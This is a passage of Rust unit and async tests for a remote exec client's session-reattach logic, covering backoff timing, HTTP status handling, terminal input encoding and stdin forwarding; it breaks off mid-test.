    fn canned_session(frames: Vec<ExecFrame>) -> ExecSession {
        canned_session_with_control(frames).0
    }

    fn canned_session_with_control(
        frames: Vec<ExecFrame>,
    ) -> (ExecSession, tokio::sync::mpsc::Receiver<ExecControl>) {
        let (tx, rx) = tokio::sync::mpsc::channel(8);
        for frame in frames {
            tx.try_send(frame).unwrap();
        }
        let (control, control_rx) = tokio::sync::mpsc::channel(256);
        let (_sid_tx, session_id) = tokio::sync::watch::channel(Some("s-1".to_owned()));
        let session = ExecSession {
            frames: rx,
            control,
            session_id,
        };
        (session, control_rx)
    }

    type AttachFn = Box<dyn Fn(Duration) -> Result<ExecSession, AttachError>>;

    /// A provider whose attach answer depends on the time since the test began.
    struct FakeLink {
        began: tokio::time::Instant,
        attach: AttachFn,
        state: Option<ExecSessionState>,
        attached_at: RefCell<Vec<u64>>,
        sizes: RefCell<Vec<(u16, u16)>>,
    }

    impl FakeLink {
        fn new(attach: AttachFn) -> Self {
            FakeLink {
                began: tokio::time::Instant::now(),
                attach,
                state: None,
                attached_at: RefCell::default(),
                sizes: RefCell::default(),
            }
        }
    }

    impl ExecLink for FakeLink {
        async fn attach(
            &self,
            session: &str,
            size: (u16, u16),
        ) -> Result<ExecSession, AttachError> {
            assert_eq!(session, "s-1");
            let at = self.began.elapsed();
            self.attached_at.borrow_mut().push(at.as_secs());
            self.sizes.borrow_mut().push(size);
            (self.attach)(at)
        }

        async fn state(&self, _session: &str) -> Option<ExecSessionState> {
            self.state
        }
    }

    fn unreachable_link() -> FakeLink {
        FakeLink::new(Box::new(|_| {
            Err(AttachError::Transport("connection refused".into()))
        }))
    }

    fn local_tty() -> (tokio::sync::mpsc::Sender<FromTty>, LocalTty) {
        let (tx, rx) = tokio::sync::mpsc::channel(64);
        let tty = LocalTty {
            rx,
            modes: RemoteModes::default(),
            size: (120, 24),
            held: HeldInput::default(),
        };
        (tx, tty)
    }

    fn typed(ch: char, modifiers: Modifiers) -> FromTty {
        FromTty::Key(KeyEvent {
            key: KeyCode::Char(ch),
            modifiers,
        })
    }

    /// THE-4683: the old loop gave up about 30 s into an outage.
    #[tokio::test(start_paused = true)]
    async fn tty_session_reattaches_after_five_minutes_of_connection_failures() {
        let link = FakeLink::new(Box::new(|at| {
            if at < Duration::from_secs(300) {
                Err(AttachError::Transport("network unreachable".into()))
            } else {
                Ok(canned_session(vec![
                    ExecFrame::Stdout(b"back".to_vec()),
                    ExecFrame::Exit(3),
                ]))
            }
        }));
        let (_keep, tty) = local_tty();
        let mut out = Vec::new();
        let end = drive(&link, "dev-1", canned_session(vec![]), None, tty, &mut out).await;
        assert_eq!(end, Ok(3));

        let at = link.attached_at.borrow();
        assert_eq!(
            at[..7],
            [1, 3, 7, 15, 30, 45, 60],
            "ladder, then every 15 s"
        );
        assert_eq!(at.last(), Some(&300));
        let out = String::from_utf8(out).unwrap();
        assert_eq!(
            out.matches("reattaching to session s-1").count(),
            1,
            "{out:?}"
        );
        assert_eq!(out.matches("Ctrl-C to stop").count(), 1, "{out:?}");
        assert_eq!(out.matches('\n').count(), 1, "one row: {out:?}");
        assert!(out.ends_with("\r\x1b[2Kback"), "{out:?}");
    }

    /// Serves `response` to one connection and returns the provider for it.
    async fn one_response_provider(
        response: &'static str,
    ) -> (thegn_svc::provider::Provider, tokio::task::JoinHandle<()>) {
        use tokio::io::{AsyncReadExt as _, AsyncWriteExt as _};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let base = format!("http://{}/v1", listener.local_addr().unwrap());
        // The listener is dropped after one request, so a retry would be a
        // transport error and never end.
        let server = tokio::spawn(async move {
            let (mut socket, _) = listener.accept().await.unwrap();
            let mut buf = [0u8; 4096];
            assert!(socket.read(&mut buf).await.unwrap() > 0);
            socket.write_all(response.as_bytes()).await.unwrap();
        });
        let provider = thegn_svc::provider::Provider::Sprites(
            thegn_svc::provider::SpritesProvider::new(&base, "test-token", "dev-1"),
        );
        (provider, server)
    }

    /// A real 404 handshake through the real provider, so the classification
    /// is covered too, down to the exit code and the printed line. The restart
    /// probe never answers here: a gone session must not wait for it.
    #[tokio::test]
    async fn a_404_for_the_session_stops_at_once_and_names_it() {
        let (provider, server) =
            one_response_provider("HTTP/1.1 404 Not Found\r\ncontent-length: 0\r\n\r\n").await;
        let link = ProviderLink {
            provider: &provider,
            id: "dev-1",
        };
        let (_keep, tty) = local_tty();
        let (mut out, mut last) = (Vec::new(), Vec::new());
        let code = tokio::time::timeout(Duration::from_secs(20), async {
            let end = drive(&link, "dev-1", canned_session(vec![]), None, tty, &mut out).await;
            assert_eq!(end.as_ref().unwrap_err().kind, LostKind::Gone);
            finish_tty(end, "dev-1", std::future::pending(), &mut last).await
        })
        .await
        .expect("a 404 must be neither retried nor probed");
        server.await.unwrap();
        assert_eq!(code, EXIT_REMOTE_LOST);
        let line = String::from_utf8(last).unwrap();
        assert!(
            line.contains("exec session s-1 on sprite dev-1 is gone"),
            "{line}"
        );
        assert!(
            line.ends_with("thegn sprite-exec dev-1 --attach s-1\n"),
            "{line}"
        );
    }

    /// A 409 says nothing about whether the session still runs.
    #[tokio::test]
    async fn a_rejected_reattach_is_retried_until_it_succeeds() {
        let (provider, server) =
            one_response_provider("HTTP/1.1 409 Conflict\r\ncontent-length: 0\r\n\r\n").await;
        let real = ProviderLink {
            provider: &provider,
            id: "dev-1",
        };
        let rejected = real.attach("s-1", (80, 24)).await.err().unwrap();
        server.await.unwrap();

        tokio::time::pause();
        let rejected = RefCell::new(Some(rejected));
        let link = FakeLink::new(Box::new(move |_| match rejected.borrow_mut().take() {
            Some(error) => Err(error),
            None => Ok(canned_session(vec![ExecFrame::Exit(4)])),
        }));
        let (_keep, tty) = local_tty();
        let mut out = Vec::new();
        let end = drive(&link, "dev-1", canned_session(vec![]), None, tty, &mut out).await;
        assert_eq!(end, Ok(4));
        assert_eq!(link.attached_at.borrow().len(), 2);
    }

    #[tokio::test]
    async fn only_a_missing_session_is_gone_and_every_other_answer_is_retried() {
        for (response, gone) in [
            ("HTTP/1.1 410 Gone\r\ncontent-length: 0\r\n\r\n", true),
            (
                "HTTP/1.1 401 Unauthorized\r\ncontent-length: 0\r\n\r\n",
                false,
            ),
            ("HTTP/1.1 409 Conflict\r\ncontent-length: 0\r\n\r\n", false),
            (
                "HTTP/1.1 429 Too Many Requests\r\ncontent-length: 0\r\n\r\n",
                false,
            ),
            (
                "HTTP/1.1 503 Service Unavailable\r\ncontent-length: 0\r\n\r\n",
                false,
            ),
            ("", false),
        ] {
            let (provider, server) = one_response_provider(response).await;
            let link = ProviderLink {
                provider: &provider,
                id: "dev-1",
            };
            let error = link.attach("s-1", (80, 24)).await.err().unwrap();
            server.await.unwrap();
            assert_eq!(matches!(error, AttachError::Gone(_)), gone, "{error:?}");
        }
    }

    #[tokio::test(start_paused = true)]
    async fn ctrl_c_stops_a_long_outage_but_is_held_during_a_short_one() {
        let link = unreachable_link();
        let (keys, tty) = local_tty();
        tokio::spawn(async move {
            keys.send(typed('c', Modifiers::CTRL)).await.unwrap();
            tokio::time::sleep(Duration::from_secs(40)).await;
            keys.send(typed('c', Modifiers::CTRL)).await.unwrap();
            std::future::pending::<()>().await;
        });
        let mut out = Vec::new();
        let lost = drive(&link, "dev-1", canned_session(vec![]), None, tty, &mut out)
            .await
            .unwrap_err();
        assert_eq!(link.began.elapsed(), Duration::from_secs(40));
        assert_eq!(lost.kind, LostKind::Stopped);
        let line = tty_lost_line("dev-1", &lost, None);
        assert!(line.contains("connection refused"), "{line}");
        assert!(
            line.ends_with("thegn sprite-exec dev-1 --attach s-1"),
            "{line}"
        );
    }

    #[tokio::test(start_paused = true)]
    async fn a_closed_terminal_ends_the_outage() {
        let link = unreachable_link();
        let (keys, tty) = local_tty();
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_secs(100)).await;
            drop(keys);
        });
        let mut out = Vec::new();
        let end = drive(&link, "dev-1", canned_session(vec![]), None, tty, &mut out).await;
        assert_eq!(end, Ok(EXIT_LOCAL_CLOSED));
        assert_eq!(link.began.elapsed(), Duration::from_secs(100));
    }

    #[tokio::test(start_paused = true)]
    async fn input_and_resizes_during_an_outage_reach_the_next_stream() {
        let (next, mut control_rx) = canned_session_with_control(vec![ExecFrame::Exit(0)]);
        let next = RefCell::new(Some(next));
        let link = FakeLink::new(Box::new(move |_| Ok(next.borrow_mut().take().unwrap())));
        let (keys, tty) = local_tty();
        // Sent while the first reattach delay runs.
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_millis(500)).await;
            for ev in [
                typed('l', Modifiers::NONE),
                typed('s', Modifiers::NONE),
                FromTty::Resize { cols: 90, rows: 30 },
            ] {
                keys.send(ev).await.unwrap();
            }
            std::future::pending::<()>().await;
        });
        let mut out = Vec::new();
        let end = drive(&link, "dev-1", canned_session(vec![]), None, tty, &mut out).await;
        assert_eq!(end, Ok(0));
        let mut sent = Vec::new();
        while let Ok(message) = control_rx.try_recv() {
            sent.push(message);
        }
        assert!(
            matches!(&sent[..], [ExecControl::Resize { cols: 90, rows: 30 }, ExecControl::Stdin(b)] if b == b"ls"),
            "{sent:?}"
        );
    }

    /// A stream that attaches and drops at once is not proof of anything; the
    /// roster decides once the budget is spent.
    #[tokio::test(start_paused = true)]
    async fn a_flapping_session_asks_the_roster_whether_it_still_runs() {
        for (state, expected) in [
            (ExecSessionState::Finished { exit_code: Some(7) }, Ok(7)),
            (ExecSessionState::Absent, Err(LostKind::Gone)),
            (
                ExecSessionState::Finished { exit_code: None },
                Err(LostKind::Gone),
            ),
        ] {
            let mut link = FakeLink::new(Box::new(|_| Ok(canned_session(vec![]))));
            link.state = Some(state);
            let (_keep, tty) = local_tty();
            let mut out = Vec::new();
            let end = drive(&link, "dev-1", canned_session(vec![]), None, tty, &mut out).await;
            assert_eq!(end.map_err(|lost| lost.kind), expected);
            assert_eq!(link.attached_at.borrow().len(), 5);
        }

        // Still running: keep going until it does exit.
        let mut link = FakeLink::new(Box::new(|at| {
            Ok(canned_session(if at < Duration::from_secs(200) {
                vec![]
            } else {
                vec![ExecFrame::Exit(0)]
            }))
        }));
        link.state = Some(ExecSessionState::Running);
        let (_keep, tty) = local_tty();
        let mut out = Vec::new();
        let end = drive(&link, "dev-1", canned_session(vec![]), None, tty, &mut out).await;
        assert_eq!(end, Ok(0));
    }

    #[test]
    fn held_input_joins_keys_keeps_escape_alone_and_is_bounded() {
        let mut held = HeldInput::default();
        for bytes in [&b"a"[..], b"b", b"\x1b", b"c"] {
            held.push(bytes.to_vec());
        }
        assert_eq!(
            held.messages,
            [b"ab".to_vec(), b"\x1b".to_vec(), b"c".to_vec()]
        );
        for _ in 0..1000 {
            held.push(b"\x1b".to_vec());
        }
        assert_eq!(held.messages.len(), HeldInput::MAX_MESSAGES);

        // Pastes are bounded by bytes and kept or dropped whole, and what was
        // typed after a dropped one is dropped with it.
        let paste = vec![b'x'; HeldInput::MAX_BYTES / 2 + 1];
        let mut held = HeldInput::default();
        held.push(paste.clone());
        held.push(paste.clone());
        held.push(b"\r".to_vec());
        assert_eq!(held.messages, [paste]);

        let mut held = HeldInput::default();
        held.push(b"ls".to_vec());
        held.push(vec![b'x'; HeldInput::MAX_BYTES + 1]);
        held.push(b"\r".to_vec());
        assert_eq!(held.messages, [b"ls".to_vec()]);
        let (session, _control_rx) = canned_session_with_control(vec![]);
        held.deliver(&session);
        held.push(b"a".to_vec());
        assert_eq!(held.messages, [b"a".to_vec()], "room again after delivery");
    }

    #[test]
    fn tty_reattach_delay_climbs_then_stays_at_fifteen_seconds() {
        let secs: Vec<u64> = (0..8).map(|n| tty_reattach_delay(n).as_secs()).collect();
        assert_eq!(secs, [1, 2, 4, 8, 15, 15, 15, 15]);
    }

    #[test]
    fn tty_lines_name_the_session_and_carry_no_control_characters() {
        assert_eq!(
            attach_command("dev-1", "s-1"),
            "thegn sprite-exec dev-1 --attach s-1"
        );
        let lost = |kind, session: Option<&str>| Lost {
            kind,
            cause: "a\x1b[31m\nb".into(),
            session: session.map(str::to_owned),
        };
        for (kind, session) in [
            (LostKind::Gone, Some("s\n1")),
            (LostKind::Stopped, Some("s\n1")),
            (LostKind::NoSession, None),
        ] {
            let line = tty_lost_line("dev\r1", &lost(kind, session), None);
            assert!(!line.contains(char::is_control), "{line:?}");
        }
        for kind in [LostKind::Gone, LostKind::Stopped] {
            let line = tty_lost_line("d", &lost(kind, Some("s-1")), None);
            assert!(line.ends_with("thegn sprite-exec d --attach s-1"), "{line}");
        }
        for long in [false, true] {
            assert!(tty_reattach_notice("dev-1", "s-1", long).contains("session s-1"));
        }
        // What a 40-column pane shows of it.
        let shown: String = tty_reattach_notice("a-16-char-sprite", "s-1", true)
            .chars()
            .take(39)
            .collect();
        assert!(
            shown.contains("Ctrl-C to stop retrying every 15"),
            "{shown}"
        );
    }

    #[test]
    fn explained_lost_line_carries_the_specific_warning() {
        let line = explained_lost_line("sprite restarted: it slept while idle");
        assert_eq!(
            line,
            "thegn: sprite restarted: it slept while idle; the remote process did not survive"
        );
        assert!(!line.contains("stream ended"));
    }

    #[test]
    fn lost_line_names_the_sprite_and_the_cause() {
        assert_eq!(
            lost_line("dev-1", "reattach failed: 404"),
            "thegn: sprite dev-1 exec stream lost (reattach failed: 404); the sprite may have suspended — the remote process did not survive"
        );
        assert!(!lost_line("a", "b").contains('\n'));
        assert_eq!(EXIT_REMOTE_LOST, 75);
    }

    #[tokio::test(start_paused = true)]
    async fn slow_future_prints_the_notice_once() {
        let notices = Cell::new(0);
        let output = with_slow_notice(
            async {
                tokio::time::sleep(Duration::from_secs(10)).await;
                "done"
            },
            WAKE_NOTICE_AFTER,
            || notices.set(notices.get() + 1),
        )
        .await;

        assert_eq!(output, "done");
        assert_eq!(notices.get(), 1);
    }

    #[tokio::test]
    async fn fast_future_prints_nothing() {
        let notices = Cell::new(0);
        let output = with_slow_notice(async { "done" }, WAKE_NOTICE_AFTER, || {
            notices.set(notices.get() + 1)
        })
        .await;

        assert_eq!(output, "done");
        assert_eq!(notices.get(), 0);
    }

    #[test]
    fn tty_mode_needs_both_terminals() {
        for (stdin_tty, stdout_tty, expected) in [
            (false, false, false),
            (false, true, false),
            (true, false, false),
            (true, true, true),
        ] {
            assert_eq!(tty_mode(stdin_tty, stdout_tty), expected);
        }
    }

    #[tokio::test]
    async fn stream_frames_passes_three_mib_through_without_a_marker() {
        let (tx, mut frames) = tokio::sync::mpsc::channel(4);
        let chunk = vec![b'x'; 1 << 20];
        for _ in 0..3 {
            tx.send(ExecFrame::Stdout(chunk.clone())).await.unwrap();
        }
        tx.send(ExecFrame::Exit(0)).await.unwrap();
        drop(tx);

        let mut output = Vec::new();
        assert_eq!(stream_frames(&mut frames, &mut output).await, Ok(0));
        assert_eq!(output, vec![b'x'; 3 << 20]);
        assert!(!output.starts_with(b"[thegn:"));
    }

    struct FlushCountingWriter {
        flushes: usize,
    }

    impl std::io::Write for FlushCountingWriter {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            Ok(bytes.len())
        }

        fn flush(&mut self) -> std::io::Result<()> {
            self.flushes += 1;
            Ok(())
        }
    }

    struct BrokenPipeWriter;

    impl std::io::Write for BrokenPipeWriter {
        fn write(&mut self, _bytes: &[u8]) -> std::io::Result<usize> {
            Err(std::io::Error::from(std::io::ErrorKind::BrokenPipe))
        }

        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    #[tokio::test]
    async fn stream_frames_flushes_each_frame() {
        let (tx, mut frames) = tokio::sync::mpsc::channel(4);
        tx.send(ExecFrame::Stdout(b"one".to_vec())).await.unwrap();
        tx.send(ExecFrame::Stdout(b"two".to_vec())).await.unwrap();
        tx.send(ExecFrame::Exit(0)).await.unwrap();

        let mut output = FlushCountingWriter { flushes: 0 };
        assert_eq!(stream_frames(&mut frames, &mut output).await, Ok(0));
        assert!(output.flushes >= 2);
    }

    #[tokio::test]
    async fn stream_frames_preserves_split_sprite_line_breaks_byte_for_byte() {
        let (tx, mut frames) = tokio::sync::mpsc::channel(4);
        tx.send(ExecFrame::Stdout(b"\x1b[>4;2m/dev/pts/0".to_vec()))
            .await
            .unwrap();
        tx.send(ExecFrame::Stdout(b"\r".to_vec())).await.unwrap();
        tx.send(ExecFrame::Stdout(b"\nok\r\n".to_vec()))
            .await
            .unwrap();
        tx.send(ExecFrame::Exit(0)).await.unwrap();

        let mut output = Vec::new();
        assert_eq!(stream_frames(&mut frames, &mut output).await, Ok(0));
        assert_eq!(output, b"\x1b[>4;2m/dev/pts/0\r\nok\r\n");
    }

    #[tokio::test]
    async fn tty_pump_preserves_split_sprite_line_breaks_byte_for_byte() {
        // A frame split inside a CRLF must reach the local tty unchanged: the
        // pump writes and flushes each stdout frame verbatim.
        let (tx, frames) = tokio::sync::mpsc::channel(8);
        let (control, _control_rx) = tokio::sync::mpsc::channel(8);
        let (_session_id_tx, session_id) = tokio::sync::watch::channel(None::<String>);
        let mut session = ExecSession {
            frames,
            control,
            session_id,
        };
        let (_tty_tx, mut tty_rx) = tokio::sync::mpsc::channel(8);
        let mut modes = RemoteModes::default();
        let mut size = (80, 24);
        let mut output = Vec::new();

        tx.send(ExecFrame::Stdout(b"\x1b[>4;2m/dev/pts/0".to_vec()))
            .await
            .unwrap();
        tx.send(ExecFrame::Stdout(b"\r".to_vec())).await.unwrap();
        tx.send(ExecFrame::Stdout(b"\nok\r\n".to_vec()))
            .await
            .unwrap();
        tx.send(ExecFrame::Exit(0)).await.unwrap();

        let end = pump(
            &mut session,
            &mut tty_rx,
            &mut modes,
            &mut size,
            &mut output,
        )
        .await;
        assert_eq!(output, b"\x1b[>4;2m/dev/pts/0\r\nok\r\n");
        assert!(matches!(end, StreamEnd::Exit(0)));
    }

    #[tokio::test]
    async fn stream_frames_stops_on_a_closed_pipe() {
        let (tx, mut frames) = tokio::sync::mpsc::channel(4);
        tx.send(ExecFrame::Stdout(b"first".to_vec())).await.unwrap();
        tx.send(ExecFrame::Stdout(b"second".to_vec()))
            .await
            .unwrap();
        drop(tx);

        let mut output = BrokenPipeWriter;
        assert_eq!(stream_frames(&mut frames, &mut output).await, Ok(141));
    }

    #[tokio::test]
    async fn stream_frames_returns_the_remote_code() {
        let (tx, mut frames) = tokio::sync::mpsc::channel(1);
        tx.send(ExecFrame::Exit(3)).await.unwrap();

        let mut output = Vec::new();
        assert_eq!(stream_frames(&mut frames, &mut output).await, Ok(3));
    }

    #[tokio::test]
    async fn stream_frames_without_exit_is_an_error() {
        let (tx, mut frames) = tokio::sync::mpsc::channel(1);
        tx.send(ExecFrame::Stdout(b"partial".to_vec()))
            .await
            .unwrap();
        drop(tx);

        let mut output = Vec::new();
        assert_eq!(
            stream_frames(&mut frames, &mut output).await,
            Err("exec stream ended without an exit status".to_string())
        );
    }

    #[test]
    fn reattach_line_names_the_sprite_attempt_and_delay() {
        assert_eq!(
            reattach_line("dev-1", 2, Duration::from_secs(2)),
            "thegn: sprite dev-1 exec stream dropped; reattaching in 2s (attempt 2/5)"
        );
        assert!(!reattach_line("a\nb", 1, Duration::from_secs(1)).contains('\n'));
        assert_eq!(STREAM_ENDED, "exec stream ended without an exit status");
    }

    #[tokio::test]
    async fn stream_session_forwards_stdin_counts_stdout_and_half_closes_on_eof() {
        let (frames_tx, mut frames) = tokio::sync::mpsc::channel(8);
        let (control, mut control_rx) = tokio::sync::mpsc::channel(8);
        let (stdin_tx, stdin_rx) = tokio::sync::mpsc::channel(8);
        let mut stdin = Some(stdin_rx);
        let mut pending = None;
        let mut sent = false;
        let mut delivered = 0;
        stdin_tx.send(b"in".to_vec()).await.unwrap();
        drop(stdin_tx);

        let remote = tokio::spawn(async move {
            let mut seen = Vec::new();
            // The control channel closing is the half-close the driver turns
            // into a stdin EOF frame; only then does the remote answer.
            while let Some(message) = control_rx.recv().await {
                seen.push(message);
            }
            frames_tx
                .send(ExecFrame::Stdout(b"out".to_vec()))
                .await
                .unwrap();
            frames_tx.send(ExecFrame::Exit(0)).await.unwrap();
            seen
        });
        let mut output = Vec::new();
        let code = {
            let mut io = StreamIo {
                control: Some(control),
                stdin: &mut stdin,
                pending: &mut pending,
                sent: &mut sent,
                delivered: &mut delivered,
            };
            stream_session(&mut frames, &mut io, &mut output).await
        };
        assert_eq!(code, Ok(0));
        assert_eq!(output, b"out");
        assert_eq!(delivered, 3);
        assert!(stdin.is_none(), "local EOF is remembered across reattaches");
        assert_eq!(pending, None);
        assert_eq!(
            remote.await.unwrap(),
            vec![ExecControl::Stdin(b"in".to_vec())]
        );
    }

    #[tokio::test]
    async fn stream_session_keeps_stdin_a_dying_session_refused_for_the_next() {
        // First attachment: its driver is already gone, so the chunk bounces.
        let (frames_tx, mut frames) = tokio::sync::mpsc::channel(8);
        let (control, control_rx) = tokio::sync::mpsc::channel(8);
        drop(control_rx);
        let (stdin_tx, stdin_rx) = tokio::sync::mpsc::channel(8);
        let mut stdin = Some(stdin_rx);
        let mut pending = None;
        let mut sent = false;
        let mut delivered = 0;
        stdin_tx.send(b"keep".to_vec()).await.unwrap();
        drop(frames_tx);
        let mut output = Vec::new();
        let first = {
            let mut io = StreamIo {
                control: Some(control),
                stdin: &mut stdin,
                pending: &mut pending,
                sent: &mut sent,
                delivered: &mut delivered,
            };
            stream_session(&mut frames, &mut io, &mut output).await
        };
        assert_eq!(first, Err(STREAM_ENDED.to_string()));
        assert!(!sent, "a refused chunk is kept, not lost");

        // Second attachment: the bounced chunk goes first, then local EOF.
        drop(stdin_tx);
        let (frames_tx, mut frames) = tokio::sync::mpsc::channel(8);
        let (control, mut control_rx) = tokio::sync::mpsc::channel(8);
        let remote = tokio::spawn(async move {
            let mut seen = Vec::new();
            while let Some(message) = control_rx.recv().await {
                seen.push(message);
            }
            frames_tx.send(ExecFrame::Exit(3)).await.unwrap();
            seen
        });
        let second = {
            let mut io = StreamIo {
                control: Some(control),
                stdin: &mut stdin,
                pending: &mut pending,
                sent: &mut sent,
                delivered: &mut delivered,
            };
            stream_session(&mut frames, &mut io, &mut output).await
        };
        assert_eq!(second, Ok(3));
        let seen = remote.await.unwrap();
        assert_eq!(seen.first(), Some(&ExecControl::Stdin(b"keep".to_vec())));
        assert_eq!(pending, None);
    }

    #[test]
    fn an_older_record_selects_only_the_api_version_whose_sprite_proves_it() {
        let both = [
            ("one".to_string(), Some("acct".to_string())),
            ("two".to_string(), Some("acct-v2".to_string())),
            ("two-again".to_string(), Some("acct-v2".to_string())),
            ("other".to_string(), Some("acct-x".to_string())),
        ];
        let unversioned = [(1, "acct".to_string()), (2, "acct".to_string())];
        let checked = older_record_candidates(&both, &unversioned, "acct");
        assert_eq!(checked, [0, 1], "each version's account once");
        let settle = |proof: &[usize]| {
            settle_older_record("sx-a", &both, &checked, |index| {
                proof.contains(&index).then_some(index)
            })
        };
        // The record is version 2's although version 1 matches its account.
        assert_eq!(settle(&[1]), Ok(Some((1, 1))));
        assert_eq!(settle(&[0]), Ok(Some((0, 0))));
        for proof in [&[][..], &[0, 1]] {
            let error = settle(proof).expect_err("ambiguous");
            assert!(error.contains("thegn env adopt sx-a"), "{error}");
            assert!(error.contains("one, two"), "{error}");
        }
        // Only the version 2 env is configured: still no match by name.
        let only_two = &both[1..2];
        let checked = older_record_candidates(only_two, &[(0, "acct".into())], "acct");
        assert_eq!(checked, [0]);
        assert!(settle_older_record("sx-a", only_two, &checked, |_| None::<()>).is_err());
        // Without a version 2 env there is nothing to check.
        let checked = older_record_candidates(&both[..1], &[], "acct");
        assert!(checked.is_empty());
        assert_eq!(
            settle_older_record("sx-a", &both[..1], &checked, |_| None::<()>),
            Ok(None)
        );
    }

    #[test]
    fn pick_sprites_env_table() {
        let candidates = vec![
            ("sprites-a".to_string(), Some("acct-a".to_string())),
            ("sprites-b".to_string(), Some("acct-b".to_string())),
        ];
        assert_eq!(pick_sprites_env(&candidates, Some("acct-b")), Ok(1));
        assert!(pick_sprites_env(&candidates, Some("acct-missing")).is_err());

        let duplicate = vec![
            ("sprites-a".to_string(), Some("acct-a".to_string())),
            ("sprites-b".to_string(), Some("acct-a".to_string())),
        ];
        assert!(pick_sprites_env(&duplicate, Some("acct-a")).is_err());
        assert_eq!(
            pick_sprites_env_named("fixture", &duplicate, Some("acct-a"), Some("sprites-b")),
            Ok(1)
        );

        let one = vec![("sprites-a".to_string(), None)];
        assert_eq!(pick_sprites_env(&one, None), Ok(0));
        let error = pick_sprites_env(&candidates, None).expect_err("ambiguous envs");
        assert!(
            error.contains("sprites-a") && error.contains("sprites-b"),
            "{error}"
        );
    }

    #[test]
    fn pick_sprites_env_errors_never_include_a_token() {
        let _env = thegn_core::testenv::EnvGuard::set(&[("SPRITES_TOKEN", "token-sentinel")]);
        let candidates = vec![
            ("sprites-a".to_string(), Some("acct-a".to_string())),
            ("sprites-b".to_string(), Some("acct-b".to_string())),
        ];
        for result in [
            pick_sprites_env(&candidates, Some("acct-missing")),
            pick_sprites_env(&candidates, None),
        ] {
            let error = result.expect_err("ambiguous account");
            assert!(!error.contains("token-sentinel"), "{error}");
        }
    }

    #[test]
    fn pty_size_falls_back_on_zero_and_saturates() {
        assert_eq!(pty_size(0, 0), (80, 24));
        assert_eq!(pty_size(120, 40), (120, 40));
        assert_eq!(pty_size(100_000, 30), (u16::MAX, 30));
    }

    #[test]
    fn remote_modes_track_cursor_and_paste_across_split_frames() {
        let mut m = RemoteModes::default();
        m.observe(b"hello\x1b[?1h");
        assert!(m.app_cursor);
        m.observe(b"\x1b[?20");
        assert!(!m.bracketed_paste, "incomplete sequence not applied yet");
        m.observe(b"04hmore");
        assert!(m.bracketed_paste);
        m.observe(b"\x1b[?1;2004l");
        assert!(!m.app_cursor && !m.bracketed_paste);
        // Unrelated private modes and plain CSI leave both alone.
        m.observe(b"\x1b[?25h\x1b[1h\x1b[?1049h");
        assert!(!m.app_cursor && !m.bracketed_paste);
        // An ESC inside a broken sequence restarts parsing.
        m.observe(b"\x1b[?1\x1b[?1h");
        assert!(m.app_cursor);
    }

    #[test]
    fn tty_env_builds_remote_terminal_identity_from_injected_host_values() {
        let env = tty_env(&|key| match key {
            "TERM" => Some("xterm-ghostty".into()),
            "COLORTERM" => Some("truecolor".into()),
            "LANG" => Some("en_US.UTF-8".into()),
            _ => None,
        });
        assert_eq!(
            env,
            vec![
                ("TERM".into(), "xterm-256color".into()),
                ("COLORTERM".into(), "truecolor".into()),
                ("LANG".into(), "C.UTF-8".into()),
            ]
        );

        let env = tty_env(&|key| match key {
            "TERM" => Some("tmux-256color".into()),
            _ => None,
        });
        assert_eq!(env, vec![("TERM".into(), "tmux-256color".into())]);
    }

    #[test]
    fn encode_input_honors_remote_modes() {
        let up = FromTty::Key(KeyEvent {
            key: KeyCode::UpArrow,
            modifiers: Modifiers::NONE,
        });
        let mut m = RemoteModes::default();
        assert_eq!(encode_input(&up, &mut m).as_deref(), Some(&b"\x1b[A"[..]));
        m.observe(b"\x1b[?1h");
        assert_eq!(encode_input(&up, &mut m).as_deref(), Some(&b"\x1bOA"[..]));

        let paste = FromTty::Paste("ls".into());
        assert_eq!(encode_input(&paste, &mut m).as_deref(), Some(&b"ls"[..]));
        m.observe(b"\x1b[?2004h");
        assert_eq!(
            encode_input(&paste, &mut m).as_deref(),
            Some(&b"\x1b[200~ls\x1b[201~"[..])
        );
        assert_eq!(
            encode_input(&FromTty::Resize { cols: 1, rows: 1 }, &mut m),
            None
        );
    }

    fn mouse(x: u16, y: u16, mouse_buttons: MouseButtons) -> FromTty {
        FromTty::Mouse(MouseEvent {
            x,
            y,
            mouse_buttons,
            modifiers: Modifiers::NONE,
        })
    }

    #[tokio::test]
    async fn coalesce_input_combines_keys_and_unbracketed_paste() {
        let first = FromTty::Key(KeyEvent {
            key: KeyCode::Char('a'),
            modifiers: Modifiers::NONE,
        });
        let (tx, mut rx) = tokio::sync::mpsc::channel(64);
        tx.send(FromTty::Key(KeyEvent {
            key: KeyCode::Char('b'),
            modifiers: Modifiers::NONE,
        }))
        .await
        .unwrap();
        tx.send(FromTty::Paste("cd".into())).await.unwrap();

        let (bytes, resize, isolated_escape) =
            coalesce_input(&first, &mut rx, &mut RemoteModes::default());
        assert_eq!(bytes, b"abcd");
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);
    }

    #[tokio::test]
    async fn coalesce_input_stops_at_resize_and_leaves_following_input_queued() {
        let first = FromTty::Key(KeyEvent {
            key: KeyCode::Char('x'),
            modifiers: Modifiers::NONE,
        });
        let third = FromTty::Key(KeyEvent {
            key: KeyCode::Char('z'),
            modifiers: Modifiers::NONE,
        });
        let (tx, mut rx) = tokio::sync::mpsc::channel(64);
        tx.send(FromTty::Resize {
            cols: 100,
            rows: 30,
        })
        .await
        .unwrap();
        tx.send(third.clone()).await.unwrap();

        let (bytes, resize, isolated_escape) =
            coalesce_input(&first, &mut rx, &mut RemoteModes::default());
        assert_eq!(bytes, b"x");
        assert_eq!(resize, Some((100, 30)));
        assert_eq!(isolated_escape, None);
        assert_eq!(rx.try_recv().unwrap(), third);
    }

    #[tokio::test]
    async fn coalesce_input_caps_queued_pastes_but_sends_one_large_paste_whole() {
        let paste = || FromTty::Paste("x".repeat(8 * 1024));
        let (tx, mut rx) = tokio::sync::mpsc::channel(64);
        for _ in 0..5 {
            tx.send(paste()).await.unwrap();
        }

        let (bytes, resize, isolated_escape) =
            coalesce_input(&paste(), &mut rx, &mut RemoteModes::default());
        assert_eq!(bytes.len(), 32 * 1024);
        assert_eq!(resize, None);
        assert_eq!(isolated_escape, None);
        assert!(matches!(rx.try_recv(), Ok(FromTty::Paste(text)) if text.len() == 8 * 1024));
        assert!(matches!(rx.try_recv(), Ok(FromTty::Paste(text)) if text.len() == 8 * 1024));
